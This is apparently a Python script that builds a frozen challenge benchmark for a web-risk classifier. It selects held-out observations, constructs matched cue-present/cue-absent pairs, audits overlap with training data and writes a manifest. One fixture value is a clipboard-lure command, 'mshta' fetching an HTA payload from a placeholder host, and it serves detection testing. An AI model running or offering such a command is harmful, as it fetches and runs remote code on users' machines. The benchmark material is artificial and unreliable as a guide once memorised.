#!/usr/bin/env python3
"""Build the frozen BABEL-1 fresh challenge set (challenge_v1): 20 observed + 20 controlled packets.

Selection, overlap audit and hashing only; no model output is read. The set is deterministic
for the fixed seed, so packets.json is byte-identical across runs.
"""
from __future__ import annotations

import hashlib
import json
import random
import re
import runpy
import sys
import types
from collections import Counter, defaultdict
from pathlib import Path

HERE = Path(__file__).resolve().parent
OUT = HERE / "challenge_v1"
ROOT = HERE.parents[1]          # halo/
REPO = ROOT.parent              # babel-1 repo root
SEED = "babel1-challenge-v1-2026-12-11"
SCRATCH = REPO / ".scratch/halo-recovery-20261209"
TRAIN_RISK = {  # rows the shipped model was (or could have been) trained on
    "training-v5-clean": SCRATCH / "training-v5-clean/risk.jsonl",
    "training-v4": SCRATCH / "training-v4/risk.jsonl",
    "training-v4-clean": SCRATCH / "training-v4-clean/risk.jsonl",
}
TRAIN_META = SCRATCH / "training-v5-clean/risk.meta.jsonl"
REPLAY = REPO / "agentshield/halo-run/sft-data-babel/replay_v2.jsonl"
PRIOR_SETS = {
    "development_v1": HERE / "development/packets.json",
    "development_v2": HERE / "development_v2/packets.json",
    "evaluation_v1": HERE / "evaluation/packets.json",
    "evaluation_v2": HERE / "evaluation_v2/packets.json",
}
PRIOR_MANIFESTS = [HERE / "development_v2/manifest.json", HERE / "evaluation_v2/manifest.json"]
SCORER = HERE / "bench_contract.py"
NEARDUP_THRESHOLD = 0.8
SHINGLE = 5
SHORTLIST = 40


def _stub_unavailable_scraper_deps() -> None:
    """The renderers import ev_common, which pulls in a crawler-only package that the host lacks.

    Rendering never calls it, so a no-op stand-in keeps this builder stdlib-only on the host.
    """
    try:
        import tldextract  # noqa: F401
    except ModuleNotFoundError:
        pkg = types.ModuleType("safetynet_data")
        pkg.__path__ = []
        mod = types.ModuleType("safetynet_data.common")
        mod.UA = "challenge-builder"
        mod.registrable = lambda host: (host or "").lower()
        sys.modules["safetynet_data"] = pkg
        sys.modules["safetynet_data.common"] = mod


_stub_unavailable_scraper_deps()
DEV2 = runpy.run_path(str(HERE / "development_v2/build_development.py"))
DEV1 = DEV2["DEV_REF"]
VECTORS = DEV2["VECTORS"]
input_hash = DEV2["input_hash"]
make_gold = DEV2["make_gold"]
render = DEV2["render"]
training_targets = DEV2["training_targets"]
masking = DEV2["masking"]
DOMAIN_RE = DEV2["DOMAIN_RE"]
from signatures import get  # noqa: E402  (path added by the development builder)
predicates = training_targets.predicates


def digest(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def file_hash(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for block in iter(lambda: f.read(1 << 20), b""):
            h.update(block)
    return h.hexdigest()


def read_jsonl(path: Path):
    with path.open(encoding="utf-8") as f:
        for line in f:
            if line.strip():
                yield json.loads(line)


def user_of(messages) -> str:
    return next(m["content"] for m in messages if m["role"] == "user")


def user_hash(messages) -> str:
    return digest(user_of(messages))


def header_host(messages) -> str:
    match = DOMAIN_RE.search(user_of(messages))
    return match.group(1).strip().lower() if match else ""


def host_variants(host: str) -> set[str]:
    host = (host or "").lower().strip(".")
    if not host:
        return set()
    return {digest(host), digest(host[4:] if host.startswith("www.") else "www." + host)}


# --------------------------------------------------------------------------- near-duplicate projection
KV = re.compile(r"([a-z0-9_.]+)=(.*?)(?=\s\|\s[a-z0-9_.]+=|\s\[src:|$)")


def projection(user: str) -> list[str]:
    """Evidence-body tokens without the shared system prompt, header line or label text.

    A literal word 5-gram over the whole body scores >0.77 for every pair of evidence files because
    the template labels dominate, so it cannot separate anything. Keeping key=value fields (plus
    page-excerpt and claim words) measures what actually varies between observations.
    """
    tokens, excerpt = [], False
    for line in user.split("\n")[1:]:
        low = line.lower()
        if low.startswith("## page excerpt"):
            excerpt = True
            continue
        if low.startswith("## "):
            excerpt = False
            continue
        if excerpt:
            tokens += re.findall(r"[a-z0-9]+", low)
            continue
        pairs = KV.findall(low)
        if pairs:
            tokens += [f"{k}={re.sub(r'\s+', '_', v.strip())}" for k, v in pairs]
        elif low.strip():
            tokens += re.findall(r"[a-z0-9]+", low)
    return tokens


def shingles(tokens: list[str]) -> set[int]:
    return {int.from_bytes(hashlib.blake2b(" ".join(tokens[i:i + SHINGLE]).encode(), digest_size=8).digest(), "big")
            for i in range(len(tokens) - SHINGLE + 1)}


class NearDupIndex:
    """Inverted index over candidate shingles; each corpus row is streamed once."""

    def __init__(self, items: dict[str, str]):
        self.sets = {key: shingles(projection(text)) for key, text in items.items()}
        self.index = defaultdict(list)
        for key, grams in self.sets.items():
            for g in grams:
                self.index[g].append(key)
        self.best: dict[str, dict[str, float]] = defaultdict(dict)   # corpus -> key -> max jaccard
        self.compared: Counter = Counter()
        self.seen: dict[str, set[str]] = defaultdict(set)

    def scan(self, corpus: str, user: str) -> None:
        sig = digest(user)
        if sig in self.seen[corpus]:
            return
        self.seen[corpus].add(sig)
        self.compared[corpus] += 1
        row = shingles(projection(user))
        if not row:
            return
        hits = Counter()
        for g in row:
            for key in self.index.get(g, ()):
                hits[key] += 1
        best = self.best[corpus]
        for key, k in hits.items():
            j = k / (len(row) + len(self.sets[key]) - k)
            if j > best.get(key, 0.0):
                best[key] = j

    def max_for(self, key: str) -> dict[str, float]:
        return {corpus: round(self.best[corpus].get(key, 0.0), 4) for corpus in self.best}


# --------------------------------------------------------------------------- exclusion sets
def load_exclusions(records, maps):
    ids, groups, domains = set(), set(), set()
    exact_sys_user, exact_user = defaultdict(set), defaultdict(set)
    corpus_users: list[tuple[str, str]] = []

    train_ids = {row["orig_id"] for row in maps["train"]}
    ids |= train_ids
    groups |= {row["group"] for row in maps["train"]}
    for oid in train_ids:
        rec = records.get(oid)
        if rec:
            for value in (rec.get("domain"), rec.get("registrable")):
                domains |= host_variants(value)

    for row in read_jsonl(TRAIN_META):
        if row.get("orig_id"):
            ids.add(row["orig_id"])
        if row.get("group"):
            groups.add(row["group"])
    for label, path in TRAIN_RISK.items():
        for row in read_jsonl(path):
            msgs = row["messages"]
            if not any(m["role"] == "user" for m in msgs):
                continue
            user = user_of(msgs)
            exact_user[label].add(digest(user))
            if any(m["role"] == "system" for m in msgs):
                exact_sys_user[label].add(input_hash(msgs))
            domains |= host_variants(header_host(msgs))
            corpus_users.append((label, user))
    for row in read_jsonl(REPLAY):
        msgs = row["messages"]
        user = user_of(msgs)
        exact_user["replay_v2"].add(digest(user))
        if any(m["role"] == "system" for m in msgs):
            exact_sys_user["replay_v2"].add(input_hash(msgs))
        corpus_users.append(("replay_v2", user))

    prior_hash_ids = set()
    for label, path in PRIOR_SETS.items():
        for p in json.loads(path.read_text(encoding="utf-8"))["packets"]:
            msgs = p["messages"]
            exact_user[label].add(user_hash(msgs))
            exact_sys_user[label].add(input_hash(msgs))
            domains |= host_variants(header_host(msgs))
            corpus_users.append((label, user_of(msgs)))
    for path in PRIOR_MANIFESTS:
        man = json.loads(path.read_text(encoding="utf-8"))
        for item in man.get("observed_lineage", []):
            prior_hash_ids.add(item["source_id_sha256"])
            groups.add(item["operator_group_sha256"])   # stored as hash; compared in hashed form below
            domains.add(item["domain_sha256"])
    return ids, groups, domains, prior_hash_ids, exact_sys_user, exact_user, corpus_users


# --------------------------------------------------------------------------- observed selection
def effective_states(record):
    masked = masking.masked_record(record, "full")
    by_vector = training_targets._by_vector if get(masked, "commerce.storefront") is True \
        else training_targets._nonstore_by_vector
    states = {}
    for vector in VECTORS:
        states[vector] = [(e["id"], e["grade"], predicates.entry_state(e["id"], masked))
                          for e in by_vector[vector]]
    return states


def observed_candidates(records, maps, ids, groups, domains, prior_hash_ids, all_sys_user):
    train_groups = {row["group"] for row in maps["train"]}
    seen_units, pool = set(), []
    held = [(split, row) for split in ("validation", "test") for row in maps[split]]
    for split, row in sorted(held, key=lambda x: digest(SEED + x[1]["orig_id"])):
        sid = row["orig_id"]
        record = records.get(sid)
        if record is None or sid in ids or digest(sid) in prior_hash_ids:
            continue
        host = (record.get("domain") or "").lower().strip(".")
        reg = (record.get("registrable") or record.get("domain") or "").lower().strip(".")
        if not host or not reg or not row.get("group") or row["group"] in train_groups:
            continue
        if digest(row["group"]) in groups or row["group"] in groups:
            continue
        if (host_variants(host) | host_variants(reg)) & domains:
            continue
        messages, target, gold = render(record)
        if input_hash(messages) in all_sys_user:
            continue
        if header_host(messages) != host and header_host(messages) != reg:
            continue    # message must expose the observation's own hostname
        if sid in seen_units:   # one record can sit in several idmap rows (views)
            continue
        seen_units.add(sid)
        pool.append({"sid": sid, "record": record, "split": split, "group": row["group"], "reg": reg,
                     "messages": messages, "target": target, "gold": gold,
                     "states": effective_states(record), "key": digest(SEED + ":" + sid)})
    return pool


def slot_matches(item, vector, role):
    status = item["gold"]["vectors"][vector]["status"]
    if role.startswith("positive"):
        return status == "positive"
    if role == "not_assessed":
        return status == "unknown"
    if role == "lookalike":
        # related cues present in the visible record but graded context-only, so no band fires
        return status == "negative" and any(g == "context_only" and st[1] for _, g, st in item["states"][vector])
    raise ValueError(role)


# --------------------------------------------------------------------------- controlled pairs
def profile(family: str) -> dict:
    """Benign, non-firing background that differs per pair so pairs are not near-copies of the dev fixtures."""
    rng = random.Random(digest(SEED + ":profile:" + family))
    return {
        "ownership.rdap.domain_age_days": rng.randint(500, 6000),
        "technical.ct_history.first_cert_age_days": rng.randint(400, 5000),
        "ownership.rdap.registration_term_days": rng.choice([730, 1095, 1460, 1825, 3650]),
        "ownership.rdap.expires_in_days": rng.randint(60, 1500),
        "technical.ct_history.n_certs": rng.randint(3, 60),
        "technical.ct_history.n_subdomains": rng.randint(1, 30),
        "content.wayback.n_months": rng.randint(12, 200),
        "content.cadence.items_per_day": round(rng.uniform(0.2, 9.0), 1),
        "content.contact.company_reg_numbers": rng.randint(1, 3),
        "factcheck.n_claims": rng.randint(2, 9),
        "agent.hidden_text.n_hidden_elements_dom": rng.randint(0, 12),
        "agent.hidden_text.html_comments": rng.randint(0, 8),
        "commerce.discount_pct_max": rng.randint(0, 45),
        "phishing.obfuscation.static_atob_eval": rng.randint(0, 2),
    }


# family, vector, setup patch (shared), decisive path, present value, absent value
FAMILIES = [
    ("chal_visible_directive_block", "prompt_injection", {}, "agent.visible_directives.inj_hits_visible", 3, 0),
    ("chal_templated_exfil_image", "prompt_injection", {}, "agent.exfil_patterns", 2, 0),
    ("chal_hidden_dom_directive", "prompt_injection", {}, "agent.hidden_text.hidden_with_directives", 2, 0),
    ("chal_mirror_story_copies", "influence_network", {}, "similarity.n_sites_lexical_ge_0_8", 4, 0),
    ("chal_state_outlet_sourcing", "influence_network", {}, "content.outlinks.state_media_share", 0.4, 0.0),
    ("chal_screenshot_template_ring", "influence_network", {}, "screenshot_near_duplicate_sites", 5, 0),
    ("chal_lookalike_host_unicode", "phishing", {}, "phishing.punycode", True, False),
    ("chal_borrowed_brand_assets", "phishing", {}, "phishing.hotlinked_brand_resources", ["brand-cdn.invalid"], []),
    ("chal_recovery_phrase_prompt", "phishing", {}, "phishing.asks_seed_phrase", True, False),
    ("chal_clipboard_shell_write", "action_lure", {}, "agent.runtime.clipboard_writes",
     ["mshta http://payload.invalid/a.hta"], []),
    ("chal_agent_file_run_command", "action_lure", {}, "agent.llms_txt.cmd_hits", 4, 0),
    ("chal_verify_human_paste", "action_lure", {}, "agent.lure.fake_captcha_with_command", True, False),
    ("chal_shop_clone_ring", "scam_commerce", {"commerce.storefront": True}, "similarity.clone_cluster_sites", 6, 1),
    ("chal_storefront_flag_flip", "scam_commerce", {"similarity.clone_cluster_sites": 5}, "commerce.storefront",
     True, False),
    ("chal_shop_twin_pair", "scam_commerce", {"commerce.storefront": True}, "similarity.clone_cluster_sites", 3, 1),
]


def neutral(record, key: str):
    token = digest(SEED + ":" + key)[:24]
    host = f"d-{token}.invalid"
    record.update({"id": f"r-{token}.invalid", "domain": host, "registrable": host,
                   "url": f"https://{host}/", "meta": {}, "source": None})
    return record


def controlled_member(family, vector, setup, path, value, role):
    record = DEV1["base_record"]("chal:" + family)
    for p, v in {**profile(family), **setup, path: value}.items():
        DEV1["set_path"](record, p, v)
    neutral(record, f"controlled:{family}:{role}")
    messages, target, gold = render(record)
    return record, messages, target, gold


def build_pair(spec):
    family, vector, setup, path, present, absent = spec
    members = {}
    for role, value in (("cue_present", present), ("cue_absent", absent)):
        _, messages, target, gold = controlled_member(family, vector, setup, path, value, role)
        members[role] = (messages, target, gold)
    gp, ga = members["cue_present"][2], members["cue_absent"][2]
    ok = gp["vectors"][vector]["status"] == "positive" and ga["vectors"][vector]["status"] == "negative"
    others = all(gp["vectors"][v]["status"] == ga["vectors"][v]["status"] for v in VECTORS if v != vector)
    if not (ok and others):
        raise ValueError(f"{family}: pair does not isolate {vector} ({gp['vectors'][vector]['status']}/"
                         f"{ga['vectors'][vector]['status']})")
    packets = []
    for role, (messages, target, gold) in members.items():
        packets.append({"id": "chalc-" + digest(SEED + f":controlled:{family}:{role}")[:24] + ".invalid",
                        "cohort": "controlled", "gold_origin": "constructed", "stage": "fresh_challenge",
                        "pair_family": family, "pair_role": role, "focus_vector": vector,
                        "decisive_condition": path, "messages": messages, "gold": gold,
                        "expected_assessment": target})
    return packets


# --------------------------------------------------------------------------- main
def support_counts(packets):
    out = {}
    for cohort in ("observed", "controlled", "all"):
        rows = [p for p in packets if cohort == "all" or p["cohort"] == cohort]
        out[cohort] = {v: {"positive": sum(p["gold"]["vectors"][v]["status"] == "positive" for p in rows),
                           "negative": sum(p["gold"]["vectors"][v]["status"] == "negative" for p in rows),
                           "not_assessed": sum(p["gold"]["vectors"][v]["status"] == "unknown" for p in rows)}
                       for v in VECTORS}
    return out


def main():
    records, maps, _, _ = DEV2["load_evidence"]()
    ids, groups, domains, prior_hash_ids, sys_user, user_only, corpus_users = load_exclusions(records, maps)
    all_sys_user = set().union(*sys_user.values())
    pool = observed_candidates(records, maps, ids, groups, domains, prior_hash_ids, all_sys_user)

    roles = ("positive_a", "positive_b", "lookalike", "not_assessed")
    ordered = {(v, r): [c for c in pool if slot_matches(c, v, r)] for v in VECTORS for r in roles}
    # ordered by sha256(seed:id) already because the pool was built in that order
    shortlist = {}
    for slot, items in ordered.items():
        shortlist[slot] = items[:SHORTLIST]
    short_items = {c["sid"]: c for lst in shortlist.values() for c in lst}

    pairs = []
    pair_candidates = {f[0]: build_pair(f) for f in FAMILIES}
    items = {c["sid"]: user_of(c["messages"]) for c in short_items.values()}
    items.update({p["id"]: user_of(p["messages"]) for ps in pair_candidates.values() for p in ps})
    nd = NearDupIndex(items)
    for corpus, user in corpus_users:
        nd.scan(corpus, user)

    def over(key):
        return max(nd.max_for(key).values() or [0.0]) >= NEARDUP_THRESHOLD

    dropped_obs = sorted({c["sid"] for c in short_items.values() if over(c["sid"])})
    dropped_pairs = [f for f, ps in pair_candidates.items() if any(over(p["id"]) for p in ps)]

    chosen, used_sid, used_unit = {}, set(), set()
    supply = {slot: len(items_) for slot, items_ in ordered.items()}
    shortfalls = {}
    for slot in sorted(ordered, key=lambda s: (supply[s], s)):
        for cand in shortlist[slot]:
            unit = (cand["group"], digest(cand["reg"]))
            if cand["sid"] in used_sid or over(cand["sid"]) or unit[0] in used_unit or unit[1] in used_unit:
                continue
            chosen[slot] = cand
            used_sid.add(cand["sid"]); used_unit |= set(unit)
            break
        else:
            shortfalls["/".join(slot)] = {"eligible_candidates": supply[slot],
                                          "reason": "no eligible candidate" if not supply[slot] else
                                          "all eligible candidates used, near-duplicate or non-disjoint"}

    observed = []
    for (vector, role), cand in sorted(chosen.items(), key=lambda kv: (VECTORS.index(kv[0][0]), roles.index(kv[0][1]))):
        observed.append({"id": "chalo-" + digest(SEED + ":" + cand["sid"])[:24] + ".invalid",
                         "cohort": "observed", "gold_origin": "weak_policy", "stage": "fresh_challenge",
                         "focus_vector": vector,
                         "focus_role": {"positive_a": "positive", "positive_b": "positive"}.get(role, role),
                         "messages": cand["messages"], "gold": cand["gold"], "expected_assessment": cand["target"],
                         "operator_group": "op-" + digest(cand["group"])[:24]})

    controlled, chosen_families = [], {}
    for vector in VECTORS:
        kept = [f for f in FAMILIES if f[1] == vector and f[0] not in dropped_pairs][:2]
        chosen_families[vector] = [f[0] for f in kept]
        for f in kept:
            controlled += pair_candidates[f[0]]
        if len(kept) < 2:
            shortfalls[f"controlled/{vector}"] = {"families_kept": len(kept), "reason": "near-duplicate drops"}

    packets = sorted(observed + controlled, key=lambda p: p["id"])
    hashes = [input_hash(p["messages"]) for p in packets]
    if len(set(hashes)) != len(hashes):
        raise AssertionError("duplicate message hash inside challenge set")
    # exact overlap must be zero; this is the freeze gate, not a report
    for label, bucket in list(sys_user.items()):
        if set(hashes) & bucket:
            raise AssertionError(f"exact message overlap with {label}")
    for label, bucket in list(user_only.items()):
        if {user_hash(p["messages"]) for p in packets} & bucket:
            raise AssertionError(f"exact user-message overlap with {label}")

    OUT.mkdir(exist_ok=True)
    packets_path = OUT / "packets.json"
    packets_path.write_text(json.dumps({"schema": "babel.packet-bench/1", "stage": "fresh_challenge",
                                        "packets": packets}, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")

    sid_by_packet = {"chalo-" + digest(SEED + ":" + c["sid"])[:24] + ".invalid": c["sid"] for c in chosen.values()}
    nd_final = {}
    for p in packets:
        key = sid_by_packet.get(p["id"], p["id"])
        nd_final[p["id"]] = nd.max_for(key)
    final_max = {corpus: max((v.get(corpus, 0.0) for v in nd_final.values()), default=0.0) for corpus in nd.best}

    # intra-set near-duplicates, excluding matched pair members which differ in one field by construction
    own = {p["id"]: shingles(projection(user_of(p["messages"]))) for p in packets}
    intra = 0
    for i, a in enumerate(packets):
        for b in packets[i + 1:]:
            if a.get("pair_family") and a.get("pair_family") == b.get("pair_family"):
                continue
            sa, sb = own[a["id"]], own[b["id"]]
            if sa and sb and len(sa & sb) / len(sa | sb) >= NEARDUP_THRESHOLD:
                intra += 1

    core = []
    core_notes = {}
    for vector in VECTORS:
        obs = [p for p in packets if p["cohort"] == "observed" and p["focus_vector"] == vector]
        pick = [next((p for p in obs if p["focus_role"] == "positive"), None),
                next((p for p in obs if p["focus_role"] == "not_assessed"), None)]
        pick = [p for p in pick if p]
        fam = chosen_families[vector][0] if chosen_families[vector] else None
        pair = [p for p in packets if p.get("pair_family") == fam] if fam else []
        pair.sort(key=lambda p: p["pair_role"])
        if len(pick) < 2 or len(pair) < 2:
            core_notes[vector] = f"short: {len(pick)} observed, {len(pair)} controlled"
        core += [p["id"] for p in pick + pair]

    packets_hash = file_hash(packets_path)
    manifest = {
        "schema": "babel.packet-bench.freeze/2", "stage": "fresh_challenge", "seed": SEED,
        "packets_sha256": packets_hash, "count": len(packets),
        "cohorts": dict(Counter(p["cohort"] for p in packets)),
        "gold_origins": dict(Counter(p["gold_origin"] for p in packets)),
        "decisions": {c: dict(Counter(p["gold"]["decision"] for p in packets if p["cohort"] == c))
                      for c in ("observed", "controlled")},
        "support_counts": support_counts(packets),
        "observed_slots": {f"{v}/{r}": ("filled" if (v, r) in chosen else "shortfall") for v in VECTORS for r in roles},
        "observed_eligible_by_slot": {f"{v}/{r}": supply[(v, r)] for v in VECTORS for r in roles},
        "shortfalls": shortfalls,
        "controlled_families": chosen_families,
        "controlled_families_dropped_near_duplicate": dropped_pairs,
        "controlled_design": "base fixture + per-pair benign profile + one decisive field; pair members differ in that single field",
        "core_subset": {"ids": sorted(core), "count": len(core), "notes": core_notes,
                        "rule": "per vector: observed positive + observed not_assessed, plus the first controlled pair"},
        "overlap_audit": {
            "exact_system_user_hash_overlap": {k: len(set(hashes) & v) for k, v in sorted(sys_user.items())},
            "exact_user_hash_overlap": {k: len({user_hash(p["messages"]) for p in packets} & v)
                                        for k, v in sorted(user_only.items())},
            "observed_source_id_overlap": sum(c["sid"] in ids for c in chosen.values()),
            "observed_domain_overlap": sum(bool((host_variants(c["reg"]) | host_variants(header_host(c["messages"]))) & domains)
                                           for c in chosen.values()),
            "near_duplicate": {
                "method": f"token {SHINGLE}-gram Jaccard over evidence-body projection (header line, system prompt and label text removed)",
                "threshold": NEARDUP_THRESHOLD,
                "rows_compared_distinct": dict(sorted(nd.compared.items())),
                "shortlisted_observed_candidates": len(short_items),
                "observed_candidates_dropped_over_threshold": len(dropped_obs),
                "controlled_families_dropped_over_threshold": len(dropped_pairs),
                "final_packets_over_threshold": sum(any(x >= NEARDUP_THRESHOLD for x in v.values()) for v in nd_final.values()),
                "final_max_jaccard_by_corpus": {k: round(v, 4) for k, v in sorted(final_max.items())},
                "intra_set_pairs_over_threshold_excluding_matched_pairs": intra,
            },
        },
        "input_sha256_sorted": sorted(hashes),
        "exclusion_sizes": {"source_ids": len(ids), "operator_groups": len(groups), "domain_hashes": len(domains)},
        "source_sha256": {
            "evidence_full": file_hash(DEV2["SOURCE"]),
            "idmaps": {s: file_hash(p) for s, p in DEV2["IDMAPS"].items()},
            "training_risk": {k: file_hash(p) for k, p in TRAIN_RISK.items()},
            "training_meta": file_hash(TRAIN_META), "replay_v2": file_hash(REPLAY),
            "prior_sets": {k: file_hash(p) for k, p in PRIOR_SETS.items()},
        },
        "scorer_bench_contract_sha256": file_hash(SCORER),
        "builder_sha256": file_hash(Path(__file__)),
        "target_policy_sha256": file_hash(HERE / "evidence/training_targets.py"),
        "predicate_table_sha256": file_hash(HERE / "evidence/predicates_v3.yaml"),
        "renderer_sha256": file_hash(HERE / "evidence/render_evidence.py"),
        "mask_policy_sha256": file_hash(HERE / "evidence/render_release_v2.py"),
        "system_prompt_sha256": digest(training_targets.SYSTEM),
        "label_limits": "Observed gold is weak-policy output of training_targets.build_target; controlled gold is "
                        "constructed from the same policy. Nothing is human-adjudicated.",
        "limitations": ["Controlled families draw on the same predicate table that defines the labels; they test "
                        "visible-cue sensitivity, not independent truth.",
                        "agent.llms_txt.cmd_hits and agent.lure.fake_captcha_with_command mechanisms overlap two disclosed "
                        "synthetic training families; the packets themselves share no message hash with training.",
                        "No model outputs were inspected during selection."],
    }
    (OUT / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    (OUT / "PROTOCOL.md").write_text(protocol(manifest), encoding="utf-8")
    print(json.dumps({"packets": len(packets), "cohorts": manifest["cohorts"], "support": manifest["support_counts"],
                      "shortfalls": shortfalls, "near_duplicate": manifest["overlap_audit"]["near_duplicate"],
                      "packets_sha256": packets_hash}, indent=2))


def protocol(m) -> str:
    sf = m["shortfalls"]
    short = "none" if not sf else "; ".join(sf)
    lines = f"""# BABEL-1 fresh challenge v1 protocol

Frozen on 2026-12-11 (seed {m['seed']}) before any model output was generated or read for it.

## Composition
- {m['count']} packets, schema babel.packet-bench/1, stage fresh_challenge. Same system prompt and evidence renderer as training.
- Observed: {m['cohorts'].get('observed', 0)} real held-out observations. Target per vector: 2 positive, 1 benign lookalike
  (related cues present, none banded), 1 not_assessed. Shortfalls: {short}.
- Controlled: {m['cohorts'].get('controlled', 0)} packets = 10 matched pairs, 2 pair families per vector. Pair members differ in one visible field
  (cue present vs absent); everything else, including a per-pair benign background, is identical.

## Labels
- Observed gold: weak-policy output of evidence/training_targets.py on the masked record. Controlled gold: the same
  policy applied to the constructed record (gold_origin constructed). Not human-adjudicated; scores measure agreement
  with the policy, not verified fraud truth. Positive means assessed p_high >= 0.5; unknown means not_assessed.

## Exclusions
- Observed candidates come only from validation/test idmap records. Excluded: any record whose source id, operator group,
  registrable domain or rendered message hash appears in the training idmap, the training risk rows (v4, v4-clean, v5-clean),
  replay_v2, development v1/v2 or evaluation v1/v2. One packet per operator group and domain.
- Controlled families use new names and values; two action_lure families reuse field mechanisms of the disclosed
  synthetic training families with different records.

## Overlap method
- Exact: sha256 of length-prefixed system+user text and of user text alone; zero matches required to freeze.
- Near-duplicate: token 5-gram Jaccard over the evidence-body projection (key=value fields, claim and excerpt words;
  header line, system prompt and template labels removed, because literal-body Jaccard exceeds 0.77 for every
  pair). Packets at or above 0.8 against any corpus above were dropped before freezing. Counts are in manifest.json.

## Metrics
- Five-vector macro-F1 from bench_contract.summarize_rows (positive/negative/unknown per vector), decision accuracy,
  unsafe-go count, benign false alerts (gold go predicted caution or no_go), citation precision and gold-support
  coverage. Report observed, controlled and all cohorts, plus the 20-packet core subset (core_subset in the manifest)
  if compute runs short. Seeds 42, 43 and 44; report the mean and each seed.

## Integrity
- manifest.json records the sha256 of packets.json, bench_contract.py, build_challenge.py and every source file.
- python3 build_challenge.py reproduces packets.json byte for byte.
"""
    return lines


if __name__ == "__main__":
    main()
